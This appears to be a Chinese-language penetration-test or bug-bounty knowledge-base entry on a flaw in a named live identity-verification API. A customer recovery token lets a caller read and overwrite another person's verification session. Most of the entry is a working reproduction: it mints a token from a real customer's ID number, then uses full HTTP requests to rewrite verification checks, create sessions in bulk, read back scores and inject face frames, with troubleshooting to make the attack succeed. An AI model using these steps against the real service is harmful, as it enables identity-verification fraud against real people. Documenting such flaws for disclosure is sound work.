# INCODE saas-api /0/omni 跨主体会话控制（attachFlow 覆盖写）

## 结论 / 根因
`saas-api.incodesmile.com` 的 `/0/omni/*` 在带 `X-Incode-Hardware-Id` 时切到设备凭据分支，**只验 JWT 签名、完全不校验 JWT 主体与目标 interview 的归属**。因此一枚由任意真实客户匿名找回链签出的 90 天 ACCESS JWT 就等于该客户在 INCODE 侧的身份，可以：

- 读该客户 interview 的完整验证流程配置；
- 用 `attachFlow` 对它反复覆盖式重挂 checks（写）；
- 空体批量新建 interview；
- 回读服务端给出的真实评分；
- 并按配套条目的 JSON/ens 契约继续向 interview 写人脸帧（形成完整写入闭环）。

## 前置
1. 真实客户 DNI + 自控邮箱，走完客户 App 匿名找回链：
   `POST /startup?email=<自控邮箱>` → `POST /startup/dni {"dni":"<8 位>"}`（RECOVER 分支）→ `POST /startup/recover/start`。
   响应 `authentication.data.token`（flow=INCODE_SESSION）即 ACCESS JWT，同响应含 `interview_id`。
2. 三头：`X-Incode-Hardware-Id: <JWT>`、`api-version: 1.0`、`Content-Type: application/json`。
3. **不请求任何 x-api-key**（带了也无害，但不能只靠它）。

## 复现

### 1) 读流程配置（跨主体读）
```http
GET /0/omni/onboarding/flow HTTP/2
Host: saas-api.incodesmile.com
api-version: 1.0
X-Incode-Hardware-Id: <客户 ACCESS JWT>
```
实测 200：
```json
{"flowId":"686d69ce638537682e4338db", "...": "...", "module":"SELFIE", "deepsightLiveness":"VIDEO"}
```
判据：200 且回出该 interview 的 flowId/module = 跨主体读成立。

### 2) attachFlow 覆盖写（3/3 变体）
```http
POST /0/omni/session/attachFlow HTTP/2
Host: saas-api.incodesmile.com
api-version: 1.0
Content-Type: application/json
X-Incode-Hardware-Id: <客户 ACCESS JWT>

{"checks":["faceRecognition"]}
```
实测 200：`{"flowId":"6af400f4633ef8f093509e4a"}`。
依次再发 `{"checks":["liveness"]}`、`{"checks":["faceRecognition","liveness"]}`，均 200 且各自返回**不同的新 flowId** —— 覆盖式重写，原流程被顶掉。

失败对照（判据反转）：
- body 空 → 400（must not be empty）
- interview 不在 flow 语境 → Flow not found
由这两类转 200 才算挂载成功。

### 3) 批量新建 interview
```http
POST /0/omni/start HTTP/2
api-version: 1.0
Content-Type: application/json
X-Incode-Hardware-Id: <任一 JWT>

{}
```
实测 200：`{"interviewId":"6af4014eca788e882c4052ba","token":"..."}`。
带 `interviewId` 想重启 → `400 Session restart disabled on Organization level`（组织级策略，正常回显）。

### 4) 回读评分（前后对照基线）
```http
POST /0/omni/finish-status HTTP/2
api-version: 1.0
Content-Type: application/json

{"interviewId":"6af4014eca788e882c4052ba"}
```
实测 200：`{"redirectionUrl":"","action":"none","scoreStatus":"FAIL"}`（另有 MANUAL_FAIL 等）。

### 5) 写入人脸帧（本链条的下一步，已实测 200）
见 `incode-omni-add-face-ens-authenticated-facewrite-200-real-score`：拿到 interview token 后 `POST /0/omni/add/face?...` + `application/json` + ens 密文 `base64Image`，200 回 `confidence:1.0, age:33, sessionStatus:Alive`，服务端真解密打分。

## 影响
攻击者可在**他人真实身份验证会话**上做写操作：把客户原本的验证流程替换成自选 checks，足以把客户的在途验证带偏（例如去掉活体只留 faceRecognition，或反之），并可用 finish-status 打到评分 oracle；进一步还能直接灌入人脸帧推进 sessionStatus。会话本身不消耗客户密码，凭一枚找回 JWT 即可。

## 边界 / 失败排查
- 401 空 body → JWT 失效/签名不符/role 非 ACCESS，重铸一枚。
- 400 Incorrect apiKey → `X-Incode-Hardware-Id` 没发出去（被代理吞头/大小写/HTTP 版本）。
- 200 但 clientId 非预期 → JWT 不是该租户的。
- attachFlow 200 后 add/face 仍 415 → 不是鉴权问题，是媒体封装；必须 JSON + WASM 加密串，不要 multipart。
- 经平台 MITM 代理时读 body，不要只看状态码。

## 关联
- 认证分支绕过与 `/0/omni/start` 建会话：kb `incode-saas-api-x-incode-hardware-id-jwt-branch-bypass-omni`
- add/face 写入闭环：kb `incode-omni-add-face-ens-authenticated-facewrite-200-real-score`
- 415 媒体封装根因：kb `incode-omni-add-face-媒体封装-415-根因是必须-json-base64image-wasm-加密`
- 取 JWT 的匿名找回链：kb `brubank-endpoint1-匿名找回下发-incode-访问-jwt-incode_session-流-找回`
- 范围边界（自有面无消费点）：kb `brubank-匿名找回链下发的-incode-access-jwt-在自有面无消费点-范围边界`